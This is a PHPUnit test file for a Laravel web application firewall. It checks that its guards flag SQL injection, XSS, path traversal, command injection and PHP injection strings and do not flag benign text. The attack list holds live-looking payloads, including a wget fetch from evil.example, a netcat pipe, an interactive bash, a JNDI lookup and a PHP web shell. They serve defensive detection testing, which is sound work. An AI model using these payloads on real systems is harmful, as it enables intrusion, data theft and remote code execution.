<?php

namespace Shieldwall\Firewall\Tests\Unit;

use Illuminate\Http\Request;
use PHPUnit\Framework\Attributes\DataProvider;
use Shieldwall\Firewall\Guards\LfiGuard;
use Shieldwall\Firewall\Guards\PatternGuard;
use Shieldwall\Firewall\Guards\PhpInjectionGuard;
use Shieldwall\Firewall\Guards\RceGuard;
use Shieldwall\Firewall\Guards\SqlInjectionGuard;
use Shieldwall\Firewall\Guards\XssGuard;
use Shieldwall\Firewall\Support\Settings;
use Shieldwall\Firewall\Tests\TestCase;

class PatternGuardTest extends TestCase
{
    /** @return array<int, PatternGuard> */
    protected function guards(): array
    {
        return [new SqlInjectionGuard, new XssGuard, new LfiGuard, new RceGuard, new PhpInjectionGuard];
    }

    protected function detect(string $value): ?string
    {
        $request = Request::create('/search', 'GET', ['q' => $value]);
        $settings = app(Settings::class);

        foreach ($this->guards() as $guard) {
            if ($violation = $guard->check($request, $settings)) {
                return $violation->type;
            }
        }

        return null;
    }

    public static function attacks(): array
    {
        return [
            // SQL injection
            ["1' OR '1'='1", 'sqli'],
            ['1 OR 1=1', 'sqli'],
            ["admin'--", 'sqli'],
            ["' UNION SELECT username, password FROM users--", 'sqli'],
            ['1 UNION/**/ALL/**/SELECT null,null', 'sqli'],
            ['-1 union%20select%201,2,3', 'sqli'],
            ["1; DROP TABLE users", 'sqli'],
            ['1 AND SLEEP(5)', 'sqli'],
            ["1' AND BENCHMARK(5000000,MD5(1))--", 'sqli'],
            ["'; WAITFOR DELAY '0:0:5'--", 'sqli'],
            ['select table_name from information_schema.tables', 'sqli'],
            ["1 AND extractvalue(1,concat(0x7e,version()))", 'sqli'],
            ['SELECT @@version', 'sqli'],
            ["\") or (\"a\"=\"a", 'sqli'],
            // XSS
            ['<script>alert(1)</script>', 'xss'],
            ['<img src=x onerror=alert(1)>', 'xss'],
            ['<svg/onload=alert(1)>', 'xss'],
            ['<a href="javascript:alert(1)">x</a>', 'xss'],
            ['javascript:alert(document.cookie)', 'xss'],
            ['%3Cscript%3Ealert(1)%3C%2Fscript%3E', 'xss'],
            ['&lt;script&gt;alert(1)&lt;/script&gt;', 'xss'],
            ['<iframe src="//evil.example">', 'xss'],
            ['<body onload="steal()">', 'xss'],
            ['"><img src=1 onmouseover=prompt(1)>', 'xss'],
            // LFI / traversal
            ['../../../../etc/passwd', 'lfi'],
            ['..%2F..%2F..%2Fetc%2Fshadow', 'lfi'],
            ['..\\..\\windows\\win.ini', 'lfi'],
            ['php://filter/convert.base64-encode/resource=index.php', 'lfi'],
            ['file:///etc/hosts', 'lfi'],
            ['/proc/self/environ', 'lfi'],
            ["image.png\0.php", 'lfi'],
            // RCE
            ['127.0.0.1; cat /etc/os-release', 'rce'],
            ['x && wget http://evil.example/x.sh', 'rce'],
            ['$(whoami)', 'rce'],
            ['`id`', 'rce'],
            ['a | nc 10.0.0.1 4444', 'rce'],
            ['${jndi:ldap://evil.example/a}', 'rce'],
            ['cat${IFS}flag.txt', 'rce'],
            ['; /bin/bash -i', 'rce'],
            // PHP injection
            ['<?php system($_GET["c"]); ?>', 'php'],
            ['eval($_POST[x])', 'php'],
            ['system("id")', 'php'],
            ['base64_decode("ZXZhbA==")', 'php'],
            ['O:8:"stdClass":1:{s:1:"a";i:1;}', 'php'],
            ['shell_exec(\'ls\')', 'php'],
        ];
    }

    #[DataProvider('attacks')]
    public function test_attack_is_detected(string $payload, string $expected): void
    {
        $this->assertSame($expected, $this->detect($payload), "Payload not detected as {$expected}: {$payload}");
    }

    public static function benign(): array
    {
        return array_map(fn ($v) => [$v], [
            'Hello world',
            "I'll select the best option from the list",
            "Let's meet at Union Station; then grab lunch",
            'Tom & Jerry',
            'rock and roll',
            'jane.doe+test@example.com',
            'C# or C++? Either is fine',
            'The answer is 1 + 1 = 2',
            '<b>bold</b> and <i>italic</i> and <p>paragraph</p>',
            'JavaScript: The Good Parts',
            'Use ../config to go up one folder',
            'I need sleep (8 hours at least)',
            'The system (as a whole) works',
            'Please include (if possible) a photo',
            "It's #1 on the charts",
            "O'Reilly and Sons",
            'Dogs; cats are great too',
            'https://example.com/page?ref=newsletter',
            'data:image/png;base64,iVBORw0KGgo=',
            'Price: $5 (sale) — 20% off',
            '100% cotton, 2 for $30',
            'select your size from the menu',
            'drop me a line; update me when ready',
            'Order #12345 - delete from cart',
            '3 < 5 and 7 > 2',
            "Rock 'n' roll",
            'Café crème — naïve résumé',
            '{"nested":{"json":"value"}}',
            'curl up with a good book',
            'The function returns $value',
        ]);
    }

    #[DataProvider('benign')]
    public function test_benign_input_is_not_flagged(string $value): void
    {
        $this->assertNull($this->detect($value), "False positive on: {$value}");
    }

    public function test_keys_and_nested_values_are_scanned(): void
    {
        $settings = app(Settings::class);

        $nested = Request::create('/x', 'POST', ['user' => ['bio' => '<script>x</script>']]);
        $this->assertSame('user.bio', (new XssGuard)->check($nested, $settings)?->field);

        $key = Request::create('/x', 'POST', ["a' OR '1'='1" => 'x']);
        $this->assertNotNull((new SqlInjectionGuard)->check($key, $settings));
    }

    public function test_excepted_fields_are_not_scanned(): void
    {
        $settings = app(Settings::class);
        config(['firewall.inputs.except' => ['password', '*_html']]);

        $request = Request::create('/x', 'POST', [
            'password' => "' OR '1'='1",
            'body_html' => '<script>ok in editor</script>',
        ]);

        $this->assertNull((new SqlInjectionGuard)->check($request, $settings));
        $this->assertNull((new XssGuard)->check($request, $settings));
    }

    public function test_path_is_scanned(): void
    {
        $request = Request::create('/files/..%2F..%2F..%2Fetc/passwd');

        $this->assertSame('lfi', (new LfiGuard)->check($request, app(Settings::class))?->type);
    }
}
